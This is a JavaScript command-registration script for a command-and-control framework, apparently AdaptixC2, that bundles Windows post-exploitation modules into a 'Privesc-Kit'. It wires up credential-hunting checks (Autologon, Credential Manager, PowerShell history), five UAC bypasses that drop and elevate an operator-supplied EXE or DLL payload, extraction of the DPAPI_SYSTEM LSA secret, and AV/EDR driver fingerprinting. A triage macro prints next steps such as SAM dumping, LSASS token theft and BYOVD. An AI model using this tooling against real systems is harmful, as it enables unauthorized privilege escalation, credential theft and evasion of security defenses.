var metadata = {
    name: "Privesc-Kit",
    description: "Privilege escalation BOFs: PrivKit enumeration, UAC bypasses, and recon gap-fillers"
};

/// PRIVKIT ENUMERATION (no-arg BOFs)

var cmd_privcheck_alwayselevated = ax.create_command("privcheck-alwayselevated", "Check if AlwaysInstallElevated is enabled", "privcheck-alwayselevated");
cmd_privcheck_alwayselevated.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "AlwaysInstallElevatedCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: AlwaysInstallElevated");
});

var cmd_privcheck_autologon = ax.create_command("privcheck-autologon", "Check for stored Autologon credentials in Winlogon registry", "privcheck-autologon");
cmd_privcheck_autologon.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "AutoLogonCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: AutoLogon");
});

var cmd_privcheck_credman = ax.create_command("privcheck-credman", "Enumerate credentials in Windows Credential Manager", "privcheck-credman");
cmd_privcheck_credman.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "CredentialManagerCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: CredentialManager");
});

var cmd_privcheck_hijackpath = ax.create_command("privcheck-hijackpath", "Check PATH for writable directories exploitable for DLL hijacking", "privcheck-hijackpath");
cmd_privcheck_hijackpath.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "HijackablePathCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: HijackablePath");
});

var cmd_privcheck_autorun = ax.create_command("privcheck-autorun", "Check for modifiable autorun executables in Run/RunOnce registry keys", "privcheck-autorun");
cmd_privcheck_autorun.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "ModifiableAutorunCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: ModifiableAutorun");
});

var cmd_privcheck_svc = ax.create_command("privcheck-svc", "Check for services with modifiable DACL permissions", "privcheck-svc");
cmd_privcheck_svc.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "ModifiableSVCCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: ModifiableSVC");
});

var cmd_privcheck_tokens = ax.create_command("privcheck-tokens", "List current token privileges and highlight exploitable ones", "privcheck-tokens");
cmd_privcheck_tokens.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "TokenPrivilegesCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: TokenPrivileges");
});

var cmd_privcheck_unquoted = ax.create_command("privcheck-unquoted", "Check for unquoted service paths", "privcheck-unquoted");
cmd_privcheck_unquoted.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "UnquotedSVCPathCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: UnquotedSVCPath");
});

var cmd_privcheck_pshistory = ax.create_command("privcheck-pshistory", "Check for PowerShell PSReadLine history with credentials", "privcheck-pshistory");
cmd_privcheck_pshistory.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "PowerShellHistoryCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: PowerShellHistory");
});

var cmd_privcheck_uac = ax.create_command("privcheck-uac", "Check UAC status, integrity level, and local admin group membership", "privcheck-uac");
cmd_privcheck_uac.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "UACStatusCheck.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "PrivKit: UACStatus");
});

var cmd_privcheck_deep = ax.create_command("privcheck-deep", "Run all 10 PrivKit privilege escalation checks", "privcheck-deep");
cmd_privcheck_deep.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let checks = [
        "privcheck-alwayselevated",
        "privcheck-autologon",
        "privcheck-credman",
        "privcheck-hijackpath",
        "privcheck-autorun",
        "privcheck-svc",
        "privcheck-tokens",
        "privcheck-unquoted",
        "privcheck-pshistory",
        "privcheck-uac"
    ];
    for (let i = 0; i < checks.length; i++) {
        ax.execute_command(id, checks[i]);
    }
    return false;
});


/// UAC BYPASSES

var cmd_uac_cmstp = ax.create_command("uac-cmstp", "UAC bypass via CmstpElevatedCOM (ICMLuaUtil elevated COM). Works on Win11 25H2.", "uac-cmstp C:\\Windows\\Tasks\\agent.exe");
cmd_uac_cmstp.addArgString("path", true);
cmd_uac_cmstp.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let path = parsed_json["path"];
    let bof_params = ax.bof_pack("cstr", [path]);
    let bof_path = ax.script_dir() + "../UAC-BOF-Bonanza/uac-CmstpElevatedCOM.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "UAC Bypass: CmstpElevatedCOM");
});

var cmd_uac_colordata = ax.create_command("uac-colordata", "UAC bypass via ColorDataProxy and elevated ICMLuaUtil COM interface", "uac-colordata C:\\Windows\\Tasks\\agent.exe");
cmd_uac_colordata.addArgString("path", true);
cmd_uac_colordata.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let path = parsed_json["path"];
    let bof_params = ax.bof_pack("cstr", [path]);
    let bof_path = ax.script_dir() + "../UAC-BOF-Bonanza/uac-ColorDataProxy.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "UAC Bypass: ColorDataProxy");
});

var cmd_uac_silentcleanup = ax.create_command("uac-silentcleanup", "UAC bypass via windir env key + SilentCleanup scheduled task (Win11 24H2). Uploads EXE payload.", "uac-silentcleanup /tmp/agent.exe");
cmd_uac_silentcleanup.addArgFile("exe", true, "EXE to execute elevated");
cmd_uac_silentcleanup.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let exe_content = parsed_json["exe"];
    let bof_params = ax.bof_pack("int,bytes", [exe_content.length, exe_content]);
    let bof_path = ax.script_dir() + "../UAC-BOF-Bonanza/uac-SilentCleanupWinDir.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "UAC Bypass: SilentCleanup (windir)");
});

var cmd_uac_editionupgrade = ax.create_command("uac-editionupgrade", "UAC bypass via windir env key + IEditionUpgradeManager elevated COM. Uploads EXE as Clipup.exe.", "uac-editionupgrade /tmp/agent.exe");
cmd_uac_editionupgrade.addArgFile("exe", true, "EXE to execute elevated (dropped as Clipup.exe)");
cmd_uac_editionupgrade.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let exe_content = parsed_json["exe"];
    let bof_params = ax.bof_pack("int,bytes", [exe_content.length, exe_content]);
    let bof_path = ax.script_dir() + "../UAC-BOF-Bonanza/uac-EditionUpgradeManager.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "UAC Bypass: EditionUpgradeManager");
});

var cmd_uac_trustedpath = ax.create_command("uac-trustedpath", "UAC bypass via fake 'C:\\Windows \\System32' directory + DLL hijack (ComputerDefaults.exe). Clean OPSEC.", "uac-trustedpath /tmp/payload.dll");
cmd_uac_trustedpath.addArgFile("dll", true, "DLL payload (dropped as Secur32.dll in fake System32)");
cmd_uac_trustedpath.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let dll_content = parsed_json["dll"];
    let bof_params = ax.bof_pack("int,bytes", [dll_content.length, dll_content]);
    let bof_path = ax.script_dir() + "../UAC-BOF-Bonanza/uac-TrustedPathDLLHijack.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "UAC Bypass: TrustedPath DLL Hijack");
});


/// RECON GAP-FILLERS (TrustedSec SA-BOF cherry-picks)

var cmd_sc_enum = ax.create_command("sc-enum", "Full service enumeration with failure actions and triggers", "sc-enum [hostname]");
cmd_sc_enum.addArgString("hostname", false);
cmd_sc_enum.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"] || "";
    let bof_params = ax.bof_pack("cstr", [hostname]);
    let bof_path = ax.script_dir() + "../SA-Extras/sa-sc_enum.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "SA: sc_enum" + (hostname ? " (" + hostname + ")" : ""));
});

var cmd_schtasks_enum = ax.create_command("schtasks-enum", "Enumerate scheduled tasks with principals and triggers", "schtasks-enum [hostname]");
cmd_schtasks_enum.addArgString("hostname", false);
cmd_schtasks_enum.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"] || "";
    let bof_params = ax.bof_pack("wstr", [hostname]);
    let bof_path = ax.script_dir() + "../SA-Extras/sa-schtasksenum.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "SA: schtasksenum" + (hostname ? " (" + hostname + ")" : ""));
});

var cmd_driversigs = ax.create_command("driversigs", "Enumerate loaded drivers and match signatures to known AV/EDR products", "driversigs");
cmd_driversigs.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "../SA-Extras/sa-driversigs.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "SA: driversigs (AV/EDR detection)");
});

var cmd_dpapi_system = ax.create_command("dpapi-system", "Extract DPAPI_SYSTEM LSA secret (machine DPAPI master key material)", "dpapi-system");
cmd_dpapi_system.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let bof_path = ax.script_dir() + "../SA-Extras/sa-get_dpapi_system.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}"`, "SA: get_dpapi_system");
});

var cmd_enum_minifilter = ax.create_command("enum-minifilter", "Enumerate kernel minifilter drivers (EDR/AV detection)", "enum-minifilter [hostname]");
cmd_enum_minifilter.addArgString("hostname", false);
cmd_enum_minifilter.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    let hostname = parsed_json["hostname"] || "";
    let bof_params = ax.bof_pack("cstr", [hostname]);
    let bof_path = ax.script_dir() + "../SA-Extras/sa-enum_filter_driver.x64.o";
    ax.execute_alias(id, cmdline, `execute bof "${bof_path}" ${bof_params}`, "SA: enum_filter_driver" + (hostname ? " (" + hostname + ")" : ""));
});


/// TRIAGE MACRO

var cmd_privesc_triage = ax.create_command("privesc-triage", "Run full privesc triage: all PrivKit checks + driver/minifilter fingerprinting + decision tree", "privesc-triage");
cmd_privesc_triage.setPreHook(function (id, cmdline, parsed_json, ...parsed_lines) {
    ax.execute_command(id, "privcheck-deep");
    ax.execute_command(id, "driversigs");
    ax.execute_command(id, "enum-minifilter");
    ax.console_message(id, "Privesc Triage", "good",
        "[+] Privesc triage complete. Next steps:\n" +
        "    SeImpersonate / SeAssignPrimaryToken → potato-dcom --token | godpotato -cmd <cmd>\n" +
        "    SeBackup / SeRestore                  → reg save HKLM\\SAM ...\n" +
        "    SeDebug                              → already SYSTEM-equivalent (token steal LSASS)\n" +
        "    SeLoadDriver                         → BYOVD\n" +
        "    AlwaysInstallElevated true/true       → msiexec /quiet wrapper\n" +
        "    Hijackable PATH                      → drop .dll in writable PATH dir\n" +
        "    UAC enabled, integrity Medium        → uac-cmstp / uac-silentcleanup / uac-trustedpath");
    return false;
});


/// REGISTRATION

var all_commands = [
    cmd_privcheck_alwayselevated, cmd_privcheck_autologon, cmd_privcheck_credman,
    cmd_privcheck_hijackpath, cmd_privcheck_autorun, cmd_privcheck_svc,
    cmd_privcheck_tokens, cmd_privcheck_unquoted, cmd_privcheck_pshistory,
    cmd_privcheck_uac, cmd_privcheck_deep,
    cmd_uac_cmstp, cmd_uac_colordata, cmd_uac_silentcleanup,
    cmd_uac_editionupgrade, cmd_uac_trustedpath,
    cmd_sc_enum, cmd_schtasks_enum, cmd_driversigs, cmd_dpapi_system, cmd_enum_minifilter,
    cmd_privesc_triage
];

var group_privesc = ax.create_commands_group("Privesc-Kit", all_commands);
ax.register_commands_group(group_privesc, ["beacon", "gopher", "kharon"], ["windows"], []);
